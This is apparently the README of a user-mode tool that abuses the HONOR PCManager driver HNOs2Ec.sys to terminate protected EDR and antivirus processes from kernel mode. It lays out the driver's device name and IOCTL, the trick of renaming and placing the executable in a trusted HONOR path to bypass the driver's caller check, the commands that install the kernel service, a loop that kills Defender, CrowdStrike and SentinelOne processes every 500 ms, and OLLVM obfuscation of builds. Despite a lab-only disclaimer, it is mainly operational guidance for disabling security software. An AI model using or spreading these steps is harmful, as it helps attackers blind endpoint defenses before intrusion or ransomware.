# HNOs2Ec-Killer-C

A user-mode BYOVD (Bring Your Own Vulnerable Driver) project that uses the
HONOR PCManager driver `HNOs2Ec.sys` to terminate processes from kernel mode,
including protected processes (PPL) such as EDR/AV services.

> **For authorized lab and educational use only.** Run only in an isolated
> VM with snapshots. This tool loads a kernel driver and repeatedly terminates
> configured processes.

## Driver information

| Item | Value |
|---|---|
| Driver | `HNOs2Ec.sys` (HONOR PCManager) |
| SHA-256 | `EBCB856723BD023C7ECB40FC71B3FF2ED3795FA08313F397569866167655DADF` |
| Device | `\\.\HNOs2EcX64` |
| IOCTL | `0x22400C` |
| Input | 4-byte PID (`DWORD`) |
| Effect | Driver terminates the target process in kernel context via `ZwTerminateProcess` |
| LOLDrivers status | Not listed as of 2026-08-15 — **re-check current LOLDrivers / Microsoft blocklist status before use** |

The driver is **not included** in this repository. Download the matching sample
from [LOLDrivers](https://www.loldrivers.io/), verify its SHA-256, and place
`HNOs2Ec.sys` next to the executable as shown below.

## Authentication bypass requirement (important)

`HNOs2Ec.sys` only allows callers whose full executable path matches one of 12
hardcoded HONOR paths (6 executable names × 2 base directories):

| Base directory | Accepted executable names |
|---|---|
| `C:\Program Files\HONOR\PCManager\` | `PCManagerMainService.exe`, `MBAMessageCenter.exe`, `MBAMonitorService.exe`, `PCManager.exe`, `MBALogSampleService.exe`, `HnPerformanceCenter.exe` |
| `C:\Program Files\HONOR\BasicService\` | Same 6 names |

If you run the tool from another path (e.g. Desktop or `C:\Users\Public`),
`CreateFile("\\\\.\\HNOs2EcX64")` is rejected by the driver with error
**537** (`STATUS_VERIFIER_STOP`). To pass the check, rename/copy the tool to one
of the accepted executable names under an accepted directory. This project's
README uses the shortest name, `PCManager.exe`:

```cmd
mkdir "C:\Program Files\HONOR\PCManager"
copy x64\Release\HNOs2Ec-Killer-C.exe "C:\Program Files\HONOR\PCManager\PCManager.exe"
copy HNOs2Ec.sys "C:\Program Files\HONOR\PCManager\"

Building

Open HNOs2Ec-Killer-C.sln in Visual Studio 2026:

- Release | x64 — ClangCL + OLLVM 16 obfuscation (-sub, -split, -fla, -bcf)
- Debug | x64 — standard MSVC v145 build (easier debugging)

Output:

x64\Release\HNOs2Ec-Killer-C.exe

OLLVM configuration is in Directory.build.props:

<LLVMInstallDir>C:\Program Files\Microsoft Visual Studio\18\Community\VC\Tools\Llvm\x64</LLVMInstallDir>
<LLVMToolsVersion>16</LLVMToolsVersion>

This requires OLLVM/Clang 16 and lib\clang\16\include to exist in that LLVM directory.

Running on the lab VM

Run from an Administrator command prompt on the VM, using the copied PCManager.exe path:

"C:\Program Files\HONOR\PCManager\PCManager.exe"

This will:

1. Create and start a kernel service (HNOs2EcKiller) for HNOs2Ec.sys.
2. Open \\.\HNOs2EcX64.
3. Scan running processes every 500 ms and send IOCTL 0x22400C with the PID of every process whose name matches the target list.
4. Keep killing matching processes if they restart, until Ctrl+C.
5. Stop and delete the service on exit.

Options

"C:\Program Files\HONOR\PCManager\PCManager.exe" --once

Scan and terminate matching processes once, then exit.

"C:\Program Files\HONOR\PCManager\PCManager.exe" --attach

Driver already loaded (for example started manually with sc start). Skip service create/start/stop and only open the device and send IOCTOs.

"C:\Program Files\HONOR\PCManager\PCManager.exe" ExtraEdr.exe AnotherAV.exe

Add extra process names to the target list for this run.

Manual driver service (optional)

sc create HNOs2EcKiller type= kernel binPath= "C:\Program Files\HONOR\PCManager\HNOs2Ec.sys"
sc start HNOs2EcKiller
"C:\Program Files\HONOR\PCManager\PCManager.exe" --attach

Cleanup:

sc stop HNOs2EcKiller
sc delete HNOs2EcKiller

Do not load a second copy of HNOs2Ec.sys under a different service name at the same time — the fixed device name will conflict (error 183).

Target process list

Edit kDefaultTargets[] in main.c to add/remove processes (common Defender/MDE/Sense, CrowdStrike, SentinelOne, etc. names are included).

You can also create targets.txt next to PCManager.exe with one process name per line:

MsMpEng.exe
MsSense.exe
MyCustomEDR.exe

Or pass extra names on the command line. Matching is case-insensitive and runs repeatedly every 500 ms.

How it works

1. Auth bypass — rename the executable to PCManager.exe and place it in C:\Program Files\HONOR\PCManager\ so the driver's IRP_MJ_CREATE path check accepts the process.
2. Load driver — install HNOs2Ec.sys as a demand-start kernel driver service and start it.
3. Open device — open \\.\HNOs2EcX64.
4. Kill loop — enumerate processes with CreateToolhelp32Snapshot, match names against the target list, and send IOCTL 0x22400C with each PID.
5. Repeat — the driver calls ZwTerminateProcess in kernel context, so protected/PPL processes can be terminated; if EDR services restart, the loop kills them again.

Notes and limitations

- Requires Administrator privileges to create/start the kernel service.
- Must run from C:\Program Files\HONOR\PCManager\ (or BasicService\) with an accepted executable name, otherwise the driver rejects CreateFile with error 537.
- Loading depends on Windows version, HVCI/VBS, and Microsoft's vulnerable driver blocklist. Check current LOLDrivers status and per-sample HVCI results.
- Driver loading, service creation, device access, and IOCTLs are observable by Defender/MDE/Sense — OLLVM obfuscation only helps static reverse engineering.
- Driver is not included; verify the SHA-256 above after downloading from LOLDrivers.
- Test only in an authorized isolated lab VM.

Credits

- HONOR PCManager HNOs2Ec.sys driver research and original PoC: BlackSnufkin/BYOVD and contributors
- LOLDrivers — vulnerable driver catalog
- Microsoft vulnerable driver blocklist
